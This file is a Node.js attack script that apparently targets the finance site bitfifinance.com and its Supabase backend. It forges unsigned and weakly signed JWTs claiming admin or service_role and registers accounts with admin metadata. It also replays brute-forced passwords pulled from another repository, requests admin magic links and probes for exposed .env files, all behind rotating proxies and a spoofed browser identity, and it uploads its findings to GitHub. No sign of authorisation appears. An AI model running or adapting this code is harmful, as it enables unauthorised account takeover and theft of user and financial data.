import fs from 'node:fs';
import crypto from 'node:crypto';
import { ProxyAgent } from 'undici';
const WEB = 'https://bitfifinance.com';
const API = 'https://api.bitfifinance.com';
const AUTH = 'https://auth.bitfifinance.com';
const ANON = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';
const RUN_ID = process.env.RUN_ID || 'bifi-manual';
const DURATION_MS = Number(process.env.DURATION_MS || 3600000);
const t0 = Date.now();
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR = { 'user-agent': UA, accept: 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9', origin: WEB, referer: WEB + '/' };
function sha(s) { return crypto.createHash('sha256').update(String(s)).digest('hex').slice(0, 16); }
function clean(s, n = 180) { return String(s || '').replace(/\s+/g, ' ').slice(0, n); }
function decodeJwt(t) { try { return JSON.parse(Buffer.from(String(t).split('.')[1].replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString()); } catch { return null; } }
function b64(o) { return Buffer.from(JSON.stringify(o)).toString('base64url'); }
function jwtNone(c) { return `${b64({ alg: 'none', typ: 'JWT' })}.${b64(c)}.`; }
function jwtHS(c, secret) { const h = b64({ alg: 'HS256', typ: 'JWT' }); const b = b64(c); return `${h}.${b}.${crypto.createHmac('sha256', secret).update(`${h}.${b}`).digest('base64url')}`; }
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const evidence = { run_id: RUN_ID, agent: 'wukong', started_at: new Date(t0).toISOString(), session: {}, checks: [], proofs: [], accepted_proof: null, side_effects: [], checkpoints: [], blockers: [] };

function loadProxies() {
  try { return fs.readFileSync('proxies.txt', 'utf8').split(/[,\s]+/).map((s) => s.trim()).filter(Boolean); } catch { return []; }
}
const proxies = loadProxies();
const dispatchers = proxies.map((p) => { try { return { raw: p, agent: new ProxyAgent(p.startsWith('http') ? p : 'http://' + p) }; } catch { return null; } }).filter(Boolean);
let proxyIdx = 0;
async function req(url, opt = {}, egress = 'direct', timeout = 12000) {
  const ac = new AbortController(); const tm = setTimeout(() => ac.abort(), timeout);
  const s0 = performance.now();
  let agent;
  if (egress === 'proxy' && dispatchers.length) agent = dispatchers[proxyIdx++ % dispatchers.length].agent;
  try {
    const res = await fetch(url, { redirect: 'manual', ...opt, signal: ac.signal, dispatcher: agent, headers: { ...HDR, ...(opt.headers || {}) } });
    const body = await res.text();
    return { status: res.status, body, ms: Math.round(performance.now() - s0), egress: egress === 'proxy' ? (agent ? 'proxy' : 'direct-fallback') : 'direct', headers: Object.fromEntries(res.headers.entries()) };
  } catch (e) { return { status: 0, body: '', ms: Math.round(performance.now() - s0), egress, err: String(e.name || e) }; } finally { clearTimeout(tm); }
}
async function reqBoth(url, opt = {}) {
  const a = await req(url, opt, 'direct');
  const b = await req(url, opt, 'proxy');
  return { direct: a, proxy: b };
}
function summarize(r, label = '') {
  return { label, status: r.status, ms: r.ms, egress: r.egress || r.direct?.egress, len: (r.body ?? r.direct?.body ?? '').length, hash: sha(r.body ?? r.direct?.body ?? ''), snippet: clean(r.body ?? r.direct?.body ?? '', 140) };
}
function log(o) { console.log(JSON.stringify({ t: new Date().toISOString(), ...o })); }
async function persist() {
  evidence.ended_at = new Date().toISOString();
  const data = JSON.stringify(evidence, null, 2);
  fs.writeFileSync('evidence.json', data);
  const token = process.env.GITHUB_TOKEN; const repo = process.env.GITHUB_REPOSITORY;
  if (!token || !repo) return;
  try {
    const h = { authorization: 'Bearer ' + token, accept: 'application/vnd.github+json', 'content-type': 'application/json', 'user-agent': 'cm-killer' };
    const g = await fetch(`https://api.github.com/repos/${repo}/contents/evidence.json?ref=main`, { headers: h });
    let shaFile; if (g.status === 200) { try { shaFile = (await g.json()).sha; } catch {} }
    const body = { message: `wukong: evidence checkpoint (${evidence.proofs.length} proofs)`, content: Buffer.from(data).toString('base64'), author: { name: 'CM Killer', email: 'cm@local' }, committer: { name: 'CM Killer', email: 'cm@local' } };
    if (shaFile) body.sha = shaFile;
    await fetch(`https://api.github.com/repos/${repo}/contents/evidence.json`, { method: 'PUT', headers: h, body: JSON.stringify(body) });
  } catch {}
}

async function refreshSession() {
  const rt = process.env.SUPABASE_REFRESH || '';
  if (!rt) { evidence.session.refresh = { ok: false, reason: 'no_refresh_token_secret' }; return { access: process.env.TARGET_ACCESS || '', refresh: '', user: null }; }
  const r = await req(AUTH + '/auth/v1/token?grant_type=refresh_token', { method: 'POST', headers: { apikey: ANON, 'content-type': 'application/json', accept: 'application/json' }, body: JSON.stringify({ refresh_token: rt }) }, 'direct', 15000);
  let j; try { j = JSON.parse(r.body); } catch {}
  if (r.status === 200 && j && j.access_token) {
    const cl = decodeJwt(j.access_token);
    evidence.session.refresh = { ok: true, status: r.status, claims: cl ? { sub: cl.sub, role: cl.role, aal: cl.aal, amr: cl.amr, email: cl.email, exp: cl.exp } : null, user_id: j.user?.id || null };
    log({ phase: 'refresh', ok: true, role: cl?.role, aal: cl?.aal });
    return { access: j.access_token, refresh: j.refresh_token || rt, user: j.user || null };
  }
  evidence.session.refresh = { ok: false, status: r.status, snippet: clean(r.body, 160) };
  log({ phase: 'refresh', ok: false, status: r.status });
  return { access: process.env.TARGET_ACCESS || '', refresh: rt, user: null };
}
let KASEY = { access: '', refresh: '', user: null };
let NORMAL = { access: '', refresh: '', user: null };
let SIGNUP = null;
async function signupUser(meta) {
  const email = `wk${Math.floor(Math.random() * 1e9)}@fullcont.org`;
  const r = await req(AUTH + '/auth/v1/signup', { method: 'POST', headers: { apikey: ANON, 'content-type': 'application/json', accept: 'application/json' }, body: JSON.stringify({ email, password: 'ProbePass!2026x', data: meta || {} }) }, 'direct', 12000);
  let j; try { j = JSON.parse(r.body); } catch {}
  const tok = j?.access_token || j?.session?.access_token || '';
  return { email, password: 'ProbePass!2026x', status: r.status, access: tok, user: j?.user || j?.session?.user || null, claims: decodeJwt(tok), body: clean(r.body, 160) };
}
function isAdminBody(r) {
  if (!r || r.status !== 200) return false;
  const b = (r.body || '').trim();
  if (!b || b.length < 12) return false;
  if (/admin_not_configured|ADMIN_API_TOKEN|non configur|"error"|unauthorized|forbidden/i.test(b)) return false;
  if (b.startsWith('<!DOCTYPE') || b.startsWith('<html')) return false;
  return true;
}
function diffPair(admin, normal) {
  return admin.status !== normal.status || admin.hash !== normal.hash || admin.len !== normal.len;
}
async function addCheck(name, url, opt, normalResp, adminResp, extra = {}) {
  const item = { name, url: url.replace(/cb=[^&]+/, 'cb=*'), normal: summarize(normalResp, 'normal'), admin: summarize(adminResp, 'admin'), diff: diffPair(adminResp, normalResp), ...extra };
  evidence.checks.push(item);
  if (evidence.checks.length > 400) evidence.checks.splice(0, 100);
  log({ phase: 'check', name, n: item.normal.status, a: item.admin.status, lenA: item.admin.len, diff: item.diff });
  return item;
}
async function replayProof(name, url, opt, normalOpt, kind) {
  const adminBoth = await reqBoth(url, opt);
  const normalBoth = await reqBoth(url, normalOpt || opt);
  const okBoth = isAdminBody(adminBoth.direct) && isAdminBody(adminBoth.proxy);
  const okAdmin = isAdminBody(adminBoth.direct) || isAdminBody(adminBoth.proxy);
  const normalDiff = diffPair(adminBoth.direct, normalBoth.direct) || diffPair(adminBoth.direct, normalBoth.proxy);
  const proof = {
    name, kind, url: url.replace(/cb=[^&]+/, 'cb=*'),
    admin: { direct: summarize(adminBoth.direct, 'admin-direct'), proxy: summarize(adminBoth.proxy, 'admin-proxy') },
    normal: { direct: summarize(normalBoth.direct, 'normal-direct'), proxy: summarize(normalBoth.proxy, 'normal-proxy') },
    two_egress_ok: okBoth, differs_from_normal: normalDiff,
    accepted: okBoth && normalDiff,
  };
  evidence.proofs.push(proof);
  log({ phase: 'proof', name, accepted: proof.accepted, two_egress: okBoth, diff: normalDiff, statuses: [adminBoth.direct.status, adminBoth.proxy.status] });
  return proof;
}

async function chain() {
  const kH = { apikey: ANON, authorization: 'Bearer ' + KASEY.access, accept: 'application/json' };
  const nH = { apikey: ANON, authorization: 'Bearer ' + (NORMAL.access || ANON), accept: 'application/json' };
  // 1. /admin SPA + admin bundle
  const adminHtml = await reqBoth(WEB + '/admin', {});
  evidence.checks.push({ name: 'admin-spa', url: WEB + '/admin', direct: summarize(adminHtml.direct), proxy: summarize(adminHtml.proxy) });
  const scripts = [...(adminHtml.direct.body || '').matchAll(/<script[^>]+src="([^"]+)"/g)].map((m) => m[1]);
  const adminApiPaths = new Set();
  for (const s of scripts.slice(0, 8)) {
    const u = s.startsWith('http') ? s : WEB + (s.startsWith('/') ? s : '/' + s);
    const r = await req(u, {}, 'direct', 12000);
    if (r.status === 200) for (const m of r.body.matchAll(/(?:["'`])(\/admin\/[A-Za-z0-9_\-?=&/.]*)(?:["'`])/g)) adminApiPaths.add(m[1]);
  }
  log({ phase: 'admin-bundle', paths: [...adminApiPaths].slice(0, 20) });
  // 2. Kasey/session RLS
  const tables = ['profiles', 'transactions', 'contracts', 'balances', 'internal_transfers', 'deposits', 'withdrawals', 'rewards', 'commissions', 'payouts', 'admin_users', 'settings', 'configs', 'notifications', 'sessions'];
  for (const t of tables) {
    const url = `${AUTH}/rest/v1/${t}?select=*&limit=3`;
    const a = await req(url, { headers: kH }, 'direct', 10000);
    const n = await req(url, { headers: nH }, 'direct', 10000);
    await addCheck('rls:' + t, url, { headers: kH }, n, a);
    if (isAdminBody(a) && diffPair(a, n) && (a.len > 40 || /admin|role|balance|amount|email/i.test(a.body))) {
      const p = await replayProof('rls:' + t, url, { headers: kH }, { headers: nH }, 'rls');
      if (p.accepted) return p;
    }
  }
  for (const p of ['/me/balances', '/me/transactions?limit=5', '/me/profile', '/me/network?period=all', '/me/sessions', '/me/security/mfa', '/me/rewards', '/me/payouts?limit=10', '/me/referral', '/me/rank']) {
    const url = API + p;
    const a = await req(url, { headers: kH }, 'direct', 10000);
    const n = await req(url, { headers: nH }, 'direct', 10000);
    await addCheck('me:' + p.split('?')[0], url, { headers: kH }, n, a);
  }
  // 3. JWT claims escalation / service_role acceptance
  const base = { sub: KASEY.user?.id || KASEY.claims?.sub || '00000000-0000-0000-0000-000000000000', aud: 'authenticated', role: 'authenticated', exp: Math.floor(Date.now() / 1000) + 7200, iat: Math.floor(Date.now() / 1000), email: KASEY.user?.email || 'probe@fullcont.org', aal: 'aal2', session_id: '00000000-0000-0000-0000-000000000000' };
  const forged = [
    ['none-service_role', jwtNone({ ...base, role: 'service_role' })],
    ['none-admin', jwtNone({ ...base, role: 'admin' })],
    ['none-appmeta-admin', jwtNone({ ...base, app_metadata: { role: 'admin', is_admin: true, provider: 'email' }, user_metadata: { role: 'admin', is_admin: true } })],
    ['hs256-anon', jwtHS({ ...base, role: 'service_role' }, ANON)],
    ['hs256-service_role', jwtHS({ ...base, role: 'service_role' }, 'service_role')],
    ['hs256-supersecret', jwtHS({ ...base, role: 'service_role' }, 'super-secret')],
  ];
  for (const [n, tok] of forged) {
    const h = { apikey: ANON, authorization: 'Bearer ' + tok, accept: 'application/json' };
    for (const [ep, url] of [['profiles', AUTH + '/rest/v1/profiles?select=*&limit=3'], ['admin-users', AUTH + '/auth/v1/admin/users?page=1&per_page=2'], ['admin-me', API + '/admin/me']]) {
      const a = await req(url, { headers: h }, 'direct', 10000);
      const nm = await req(url, { headers: nH }, 'direct', 10000);
      await addCheck(`jwt:${n}:${ep}`, url, { headers: h }, nm, a, { claims_role: decodeJwt(tok)?.role });
      if (isAdminBody(a) && diffPair(a, nm)) {
        const p = await replayProof(`jwt:${n}:${ep}`, url, { headers: h }, { headers: nH }, 'jwt');
        if (p.accepted) return p;
      }
    }
  }
  // 4. signup / PUT metadata admin
  if (!SIGNUP) {
    SIGNUP = await signupUser({ role: 'admin', is_admin: true, admin: true });
    evidence.side_effects.push({ type: 'junk_signup', email: SIGNUP.email, status: SIGNUP.status, note: 'accepted side effect; metadata probe' });
    if (SIGNUP.access) {
      const put = await req(AUTH + '/auth/v1/user', { method: 'PUT', headers: { apikey: ANON, authorization: 'Bearer ' + SIGNUP.access, 'content-type': 'application/json', accept: 'application/json' }, body: JSON.stringify({ data: { role: 'admin', is_admin: true, admin: true } }) }, 'direct', 12000);
      evidence.checks.push({ name: 'signup-put-meta', status: put.status, len: put.body.length, snippet: clean(put.body, 140) });
    }
  }
  if (SIGNUP?.access) {
    const sH = { apikey: ANON, authorization: 'Bearer ' + SIGNUP.access, accept: 'application/json' };
    for (const [ep, url] of [['profiles', AUTH + '/rest/v1/profiles?select=*&limit=3'], ['admin-users', AUTH + '/auth/v1/admin/users?page=1&per_page=2'], ['admin-me', API + '/admin/me'], ['me-profile', API + '/me/profile']]) {
      const a = await req(url, { headers: sH }, 'direct', 10000);
      const nm = await req(url, { headers: nH }, 'direct', 10000);
      await addCheck('signup:' + ep, url, { headers: sH }, nm, a);
      if (isAdminBody(a) && diffPair(a, nm)) {
        const p = await replayProof('signup:' + ep, url, { headers: sH }, { headers: nH }, 'signup');
        if (p.accepted) return p;
      }
    }
  }
  // 5. admin endpoints variants + X-Admin-Token
  const adminEndpoints = new Set(['/admin/me', '/admin/panel/stats', '/admin/users', '/admin/users?limit=1', '/admin/', '/admin//', ...adminApiPaths]);
  for (const p of [...adminEndpoints].slice(0, 30)) {
    const url = API + (p.startsWith('/admin') ? p : '/admin' + p);
    const variants = [
      ['kasey', { ...kH }],
      ['kasey-junk-admin-token', { ...kH, 'x-admin-token': 'junk' }],
      ['kasey-empty-admin-token', { ...kH, 'x-admin-token': '' }],
      ['junk-bearer', { apikey: ANON, authorization: 'Bearer junk', accept: 'application/json' }],
      ['anon', { apikey: ANON, accept: 'application/json' }],
    ];
    for (const [vn, h] of variants) {
      const a = await req(url, { headers: h }, 'direct', 10000);
      const nm = await req(url, { headers: nH }, 'direct', 10000);
      await addCheck(`admin:${vn}:${p}`, url, { headers: h }, nm, a);
      if (isAdminBody(a) && diffPair(a, nm)) {
        const pobj = await replayProof(`admin:${vn}:${p}`, url, { headers: h }, { headers: nH }, 'admin-endpoint');
        if (pobj.accepted) return pobj;
      }
    }
  }
  // 6. Baihu / Xuanwu hits
  let baihu = null, xuanwu = null;
  try {
    const r = await req('https://raw.githubusercontent.com/CMCreators237/bifi-baihu-brute/main/hits.json?cb=' + Date.now(), {}, 'direct', 10000);
    if (r.status === 200) baihu = JSON.parse(r.body);
  } catch {}
  try {
    const r = await req('https://raw.githubusercontent.com/CMCreators237/bifi-xuanwu-pentest/main/findings.json?cb=' + Date.now(), {}, 'direct', 10000);
    if (r.status === 200) xuanwu = JSON.parse(r.body);
  } catch {}
  evidence.checks.push({ name: 'intel-baihu', hits: baihu?.hits?.length || 0, enum_candidates: (baihu?.enumeration || []).filter((x) => x.candidate_valid).length });
  evidence.checks.push({ name: 'intel-xuanwu', strongest: xuanwu?.strongest?.length || 0, probes: xuanwu?.total_probes || 0 });
  for (const hit of (baihu?.hits || []).slice(0, 6)) {
    if (!hit.email || !hit.password) continue;
    const r = await req(AUTH + '/auth/v1/token?grant_type=password', { method: 'POST', headers: { apikey: ANON, 'content-type': 'application/json', accept: 'application/json' }, body: JSON.stringify({ email: hit.email, password: hit.password }) }, 'direct', 12000);
    let tok; try { tok = JSON.parse(r.body).access_token || JSON.parse(r.body).session?.access_token; } catch {}
    if (tok) {
      const h = { apikey: ANON, authorization: 'Bearer ' + tok, accept: 'application/json' };
      for (const [ep, url] of [['admin-me', API + '/admin/me'], ['admin-users', API + '/admin/users?limit=1'], ['profiles', AUTH + '/rest/v1/profiles?select=*&limit=3']]) {
        const a = await req(url, { headers: h }, 'direct', 10000);
        const nm = await req(url, { headers: nH }, 'direct', 10000);
        await addCheck(`baihu-hit:${hit.email}:${ep}`, url, { headers: h }, nm, a);
        if (isAdminBody(a) && diffPair(a, nm)) {
          const p = await replayProof(`baihu-hit:${hit.email}:${ep}`, url, { headers: h }, { headers: nH }, 'brute-hit');
          if (p.accepted) return p;
        }
      }
    }
  }
  for (const sus of (xuanwu?.handoff?.strongest || xuanwu?.strongest || []).slice(0, 10)) {
    if (!sus || !sus.name) continue;
    const map = { rest: AUTH + '/rest/v1/', admin: API + '/admin/', me: API + '/me/', 'render-origin': 'https://bitfi-api.onrender.com' };
    const base = map[sus.group] || API + '/admin/';
    const path = sus.name.startsWith('/') ? sus.name : '/' + sus.name;
    const url = sus.group === 'rest' || sus.group === 'me' ? API + path : base + path.replace(/^\/+/, '');
    const a = await req(url, { headers: kH }, 'direct', 10000);
    const nm = await req(url, { headers: nH }, 'direct', 10000);
    await addCheck('xuanwu-replay:' + sus.group + ':' + sus.name, url, { headers: kH }, nm, a);
    if (isAdminBody(a) && diffPair(a, nm)) {
      const p = await replayProof('xuanwu-replay:' + sus.group + ':' + sus.name, url, { headers: kH }, { headers: nH }, 'xuanwu');
      if (p.accepted) return p;
    }
  }
  // 7. Supabase admin API
  for (const [n, path, opt] of [
    ['admin-users-kasey', '/auth/v1/admin/users?page=1&per_page=2', { headers: kH }],
    ['admin-users-anon', '/auth/v1/admin/users?page=1&per_page=2', { headers: { apikey: ANON, accept: 'application/json' } }],
    ['generate-link-kasey', '/auth/v1/admin/generate_link', { method: 'POST', headers: { ...kH, 'content-type': 'application/json' }, body: JSON.stringify({ type: 'magiclink', email: 'admin@bitfifinance.com' }) }],
    ['generate-link-anon', '/auth/v1/admin/generate_link', { method: 'POST', headers: { apikey: ANON, 'content-type': 'application/json', accept: 'application/json' }, body: JSON.stringify({ type: 'magiclink', email: 'admin@bitfifinance.com' }) }],
  ]) {
    const url = AUTH + path;
    const a = await req(url, opt, 'direct', 10000);
    const nm = await req(url, { headers: nH, ...(opt.method ? { method: opt.method, body: opt.body } : {}) }, 'direct', 10000);
    await addCheck('supabase-admin:' + n, url, opt, nm, a);
    if (isAdminBody(a) && diffPair(a, nm)) {
      const p = await replayProof('supabase-admin:' + n, url, opt, { headers: nH }, 'supabase-admin');
      if (p.accepted) return p;
    }
  }
  // 8. Render origin diagnostics
  for (const p of ['/env', '/.env', '/debug', '/metrics', '/health', '/admin/me', '/openapi.json', '/__debug']) {
    const url = 'https://bitfi-api.onrender.com' + p;
    const a = await req(url, {}, 'direct', 10000);
    const nm = await req(url, {}, 'proxy', 10000);
    evidence.checks.push({ name: 'render:' + p, direct: summarize(a), proxy: summarize(nm) });
    if (isAdminBody(a) && a.len > 60 && /ADMIN|SECRET|TOKEN|KEY|env|service/i.test(a.body)) {
      const pobj = await replayProof('render:' + p, url, {}, {}, 'render-leak');
      if (pobj.accepted) return pobj;
    }
  }
  // 9. Helio only if configured
  const fid = process.env.HELIO_FID, hid = process.env.HELIO_SECRET;
  if (fid && hid) {
    const r = await req(`https://api.hel.io/v1/user/balance?fid=${encodeURIComponent(fid)}`, { headers: { 'x-api-key': hid, accept: 'application/json' } }, 'direct', 12000);
    evidence.checks.push({ name: 'helio-balance', status: r.status, len: r.body.length, hash: sha(r.body), snippet: clean(r.body, 140) });
  } else evidence.checks.push({ name: 'helio', skipped: 'no_helio_secret_in_repo' });
  return null;
}

async function main() {
  log({ phase: 'start', run_id: RUN_ID, proxies: dispatchers.length, duration_ms: DURATION_MS });
  KASEY = await refreshSession();
  if (!KASEY.access) {
    const su = await signupUser({ role: 'user' });
    KASEY = { access: su.access, refresh: '', user: su.user };
    evidence.side_effects.push({ type: 'fallback_signup', email: su.email, status: su.status });
    evidence.session.claims = su.claims ? { sub: su.claims.sub, role: su.claims.role, aal: su.claims.aal } : null;
  }
  evidence.session.refreshed_at = new Date().toISOString();
  NORMAL = await signupUser({ role: 'user' });
  log({ phase: 'normal-session', ok: Boolean(NORMAL.access), status: NORMAL.status });
  evidence.checks.push({ name: 'normal-session', status: NORMAL.status, has_token: Boolean(NORMAL.access) });
  let iter = 0;
  while (Date.now() - t0 < DURATION_MS) {
    iter++;
    const p = await chain();
    if (p && p.accepted) {
      evidence.accepted_proof = p;
      log({ phase: 'accepted', name: p.name, kind: p.kind });
      break;
    }
    evidence.checkpoints.push({ t: new Date().toISOString(), iter, checks: evidence.checks.length, proofs: evidence.proofs.length, sides: evidence.side_effects.length });
    await persist();
    const left = DURATION_MS - (Date.now() - t0);
    if (left <= 120000) break;
    await sleep(Math.min(180000, left));
  }
  if (!evidence.accepted_proof) {
    evidence.checkpoints.push({ t: new Date().toISOString(), final: true, note: 'no two-egress privileged proof; best partial evidence recorded' });
  }
  await persist();
  log({ phase: 'done', accepted: Boolean(evidence.accepted_proof), checks: evidence.checks.length, proofs: evidence.proofs.length, iterations: iter });
  for (const d of dispatchers) { try { await d.agent.close(); } catch {} }
  process.exit(0);
}
main();
